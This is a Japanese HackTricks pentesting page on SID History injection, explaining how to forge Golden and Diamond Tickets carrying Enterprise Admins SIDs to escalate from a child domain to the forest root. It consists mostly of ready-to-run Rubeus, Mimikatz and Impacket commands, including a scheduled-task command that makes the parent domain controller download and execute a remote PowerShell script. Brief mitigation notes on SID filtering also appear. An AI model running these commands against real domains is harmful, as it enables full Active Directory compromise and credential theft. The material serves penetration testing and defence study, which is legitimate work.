# <span class="translation-source-anchor" id="sid-history-injection"></span>SID履歴のインジェクション

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="sid-history-injection-attack"></span>SID 履歴注入攻撃

**SID 履歴注入攻撃**の目的は、以前のドメインのリソースへのアクセスを維持しながら、**ドメイン間でユーザーを移行**できるようにすることです。これは、ユーザーの以前のセキュリティ識別子（SID）を新しいアカウントの**SID 履歴に組み込む**ことで実現します。特筆すべき点として、このプロセスを悪用し、親ドメインの高い権限を持つグループ（Enterprise Admins や Domain Admins など）の SID を SID 履歴に追加することで、不正なアクセス権を付与できます。この悪用により、親ドメイン内のすべてのリソースにアクセスできるようになります。<sup>[[1]](#references)[[2]](#references)</sup>

この攻撃を実行する方法は2つあります。**Golden Ticket**または**Diamond Ticket**を作成する方法です。

**「Enterprise Admins」** グループの SID を特定するには、まずルートドメインの SID を確認する必要があります。特定したら、ルートドメインの SID の末尾に `-519` を追加して、Enterprise Admins グループの SID を構成できます。たとえば、ルートドメインの SID が `S-1-5-21-280534878-1496970234-700767426` の場合、「Enterprise Admins」グループの SID は `S-1-5-21-280534878-1496970234-700767426-519` になります。<sup>[[1]](#references)</sup>

末尾が **512** の **Domain Admins** グループを使うこともできます。

別のドメインにあるグループ（たとえば「Domain Admins」）の SID を調べるもう1つの方法は、次のとおりです。

```bash
Get-DomainGroup -Identity "Domain Admins" -Domain parent.io -Properties ObjectSid
```


> [!WARNING]
> 信頼関係で SID 履歴を無効にすると、この攻撃が失敗する可能性があることに注意してください。

[**ドキュメント**](https://technet.microsoft.com/library/cc835085.aspx)によると、<sup>[[3]](#references)</sup>
- netdom ツールを使用した**フォレスト信頼での SIDHistory の無効化**（`netdom trust /domain: /EnableSIDHistory:no on the domain controller`）
- netdom ツールを使用した**外部信頼への SID フィルター クォランティンの適用**（`netdom trust /domain: /quarantine:yes on the domain controller`）
- **単一フォレスト内のドメイン信頼への SID フィルタリングの適用**は、サポートされていない構成であり、破壊的な変更を引き起こす可能性があるため推奨されません。フォレスト内のドメインを信頼できない場合、そのドメインをフォレストのメンバーにしてはなりません。この場合、信頼できるドメインと信頼できないドメインをまず別々のフォレストに分割し、フォレスト間信頼に SID フィルタリングを適用する必要があります

この回避方法の詳細については、こちらの記事をご確認ください。 [**https://itm8.com/articles/sid-filter-as-security-boundary-between-domains-part-4**](https://itm8.com/articles/sid-filter-as-security-boundary-between-domains-part-4)<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="diamond-ticket-rubeus--krbtgt-aes256"></span>Diamond Ticket（Rubeus + KRBTGT-AES256）

前回これを試したときは、引数 **`/ldap`** を追加する必要がありました。

```bash
# Use the /sids param
Rubeus.exe diamond /tgtdeleg /ticketuser:Administrator /ticketuserid:500 /groups:512 /sids:S-1-5-21-378720957-2217973887-3501892633-512 /krbkey:390b2fdb13cc820d73ecf2dadddd4c9d76425d4c2156b89ac551efb9d591a8aa /nowrap /ldap

# Or a ptt with a golden ticket
## The /ldap command will get the details from the LDAP (so you don't need to put the SID)
## The /printcmd option will print the complete command if later you want to generate a token offline
Rubeus.exe golden /rc4:<krbtgt hash> /domain:<child_domain> /sid:<child_domain_sid>  /sids:<parent_domain_sid>-519 /user:Administrator /ptt /ldap /nowrap /printcmd

#e.g.

execute-assembly ../SharpCollection/Rubeus.exe golden /user:Administrator /domain:current.domain.local /sid:S-1-21-19375142345-528315377-138571287 /rc4:12861032628c1c32c012836520fc7123 /sids:S-1-5-21-2318540928-39816350-2043127614-519 /ptt /ldap /nowrap /printcmd

# You can use "Administrator" as username or any other string
```

### <span class="translation-source-anchor" id="golden-ticket-mimikatz-with-krbtgt-aes256"></span>KRBTGT-AES256 を使用した Golden Ticket（Mimikatz）

```bash
mimikatz.exe "kerberos::golden /user:Administrator /domain:<current_domain> /sid:<current_domain_sid> /sids:<victim_domain_sid_of_group> /aes256:<krbtgt_aes256> /startoffset:-10 /endin:600 /renewmax:10080 /ticket:ticket.kirbi" "exit"

/user is the username to impersonate (could be anything)
/domain is the current domain.
/sid is the current domain SID.
/sids is the SID of the target group to add ourselves to.
/aes256 is the AES256 key of the current domain's krbtgt account.
--> You could also use /krbtgt:<HTML of krbtgt> instead of the "/aes256" option
/startoffset sets the start time of the ticket to 10 mins before the current time.
/endin sets the expiry date for the ticket to 60 mins.
/renewmax sets how long the ticket can be valid for if renewed.

# The previous command will generate a file called ticket.kirbi
# Just loading you can perform a dcsync attack agains the domain
```

Golden Ticket の詳細については、こちらをご覧ください。


{{#ref}}
golden-ticket.md
{{#endref}}


ダイヤモンドチケットの詳細はこちらをご確認ください。


{{#ref}}
diamond-ticket.md
{{#endref}}

```bash
.\asktgs.exe C:\AD\Tools\kekeo_old\trust_tkt.kirbi CIFS/mcorp-dc.moneycorp.local
.\kirbikator.exe lsa .\CIFS.mcorpdc.moneycorp.local.kirbi
ls \\mcorp-dc.moneycorp.local\c$
```

侵害されたドメインのKRBTGTハッシュを使用して、ルートドメインのDAまたはエンタープライズ管理者に権限を昇格します。

```bash
Invoke-Mimikatz -Command '"kerberos::golden /user:Administrator /domain:dollarcorp.moneycorp.local /sid:S-1-5-211874506631-3219952063-538504511 /sids:S-1-5-21-280534878-1496970234700767426-519 /krbtgt:ff46a9d8bd66c6efd77603da26796f35 /ticket:C:\AD\Tools\krbtgt_tkt.kirbi"'

Invoke-Mimikatz -Command '"kerberos::ptt C:\AD\Tools\krbtgt_tkt.kirbi"'

gwmi -class win32_operatingsystem -ComputerName mcorpdc.moneycorp.local

schtasks /create /S mcorp-dc.moneycorp.local /SC Weekely /RU "NT Authority\SYSTEM" /TN "STCheck114" /TR "powershell.exe -c 'iex (New-Object Net.WebClient).DownloadString(''http://172.16.100.114:8080/pc.ps1''')'"

schtasks /Run /S mcorp-dc.moneycorp.local /TN "STCheck114"
```

攻撃によって取得した権限を使って、新しいドメインで、たとえばDCSync攻撃を実行できます。


{{#ref}}
dcsync.md
{{#endref}}

### <span class="translation-source-anchor" id="from-linux"></span>Linuxの場合

#### <span class="translation-source-anchor" id="manual-with-ticketerpy"></span>[ticketer.py](https://github.com/SecureAuthCorp/impacket/blob/master/examples/ticketer.py)を使った手動での方法

```bash
# This is for an attack from child to root domain
# Get child domain SID
lookupsid.py <child_domain>/username@10.10.10.10 | grep "Domain SID"
# Get root domain SID
lookupsid.py <child_domain>/username@10.10.10.10 | grep -B20 "Enterprise Admins" | grep "Domain SID"

# Generate golden ticket
ticketer.py -nthash <krbtgt_hash> -domain <child_domain> -domain-sid <child_domain_sid> -extra-sid <root_domain_sid> Administrator

# NOTE THAT THE USERNAME ADMINISTRATOR COULD BE ACTUALLY ANYTHING
# JUST USE THE SAME USERNAME IN THE NEXT STEPS

# Load ticket
export KRB5CCNAME=hacker.ccache

# psexec in domain controller of root
psexec.py <child_domain>/Administrator@dc.root.local -k -no-pass -target-ip 10.10.10.10
```

#### <span class="translation-source-anchor" id="automatic-using-raisechildpy"></span>[raiseChild.py](https://github.com/SecureAuthCorp/impacket/blob/master/examples/raiseChild.py)を使った自動化

これは、**子ドメインから親ドメインへの権限昇格を自動化する**Impacketスクリプトです。スクリプトには以下が必要です。

- 対象のドメインコントローラー
- 子ドメインの管理者ユーザーの認証情報

処理の流れは次のとおりです。

- 親ドメインのEnterprise AdminsグループのSIDを取得する
- 子ドメインのKRBTGTアカウントのハッシュを取得する
- Golden Ticketを作成する
- 親ドメインにログインする
- 親ドメインのAdministratorアカウントの認証情報を取得する
- `target-exec`スイッチが指定されている場合、Psexecを介して親ドメインのドメインコントローラーに認証します。

```bash
raiseChild.py -target-exec 10.10.10.10 <child_domain>/username
```

## <span class="translation-source-anchor" id="references"></span>参考資料

- [1] [巧妙なActive Directory永続化 #14：SID History - adsecurity.org](https://adsecurity.org/?p=1772)
- [2] [セキュリティ識別子（SID）とは？ - SentinelOne](https://www.sentinelone.com/blog/windows-sid-history-injection-exposure-blog/)
- [3] [信頼関係に関するセキュリティ上の考慮事項 - Microsoft TechNet](https://technet.microsoft.com/library/cc835085.aspx)
- [4] [itm8.com - ドメイン間のセキュリティ境界としてのSIDフィルター（パート4）](https://itm8.com/articles/sid-filter-as-security-boundary-between-domains-part-4)

{{#include ../../banners/hacktricks-training.md}}

